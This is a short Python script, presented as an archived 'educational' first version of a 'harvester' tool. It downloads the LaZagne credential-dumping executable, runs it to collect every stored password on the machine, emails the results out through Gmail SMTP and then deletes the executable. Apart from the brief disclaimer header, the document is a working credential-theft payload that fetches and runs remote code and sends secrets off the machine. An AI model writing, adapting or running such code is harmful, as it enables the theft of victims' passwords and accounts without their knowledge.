# =====================================================================
# v0.1 - Initial Version (Archived)
# This is the ORIGINAL version of the tool, kept for reference only.
# It contains known issues (shell=True, no timeouts, hardcoded creds).
# DO NOT RUN AS-IS. See src/harvester.py for the hardened version.
# FOR EDUCATIONAL PURPOSES ONLY.
# =====================================================================
import requests
import subprocess
import os
import smtplib
import tempfile

def send_mail(email, password, message):
    server = smtplib.SMTP("smtp.gmail.com", 587)
    server.starttls()
    server.login(email, password)
    server.sendmail(email, email, message)
    server.quit()

def download(url):
    get_reponse = requests.get(url)
    file_name = url.split("/")[-1]
    with open(file_name, "wb") as out_file:
        out_file.write(get_reponse.content)

temp_directory = tempfile.gettempdir()
os.chdir(temp_directory)
download("https://github.com/AlessandroZ/LaZagne/releases/download/2.4.3/lazagne.exe")
result = subprocess.check_output("lazagne.exe all", shell=True)
send_mail("Enter your email", "Enter the password", result)
os.remove("lazagne.exe")
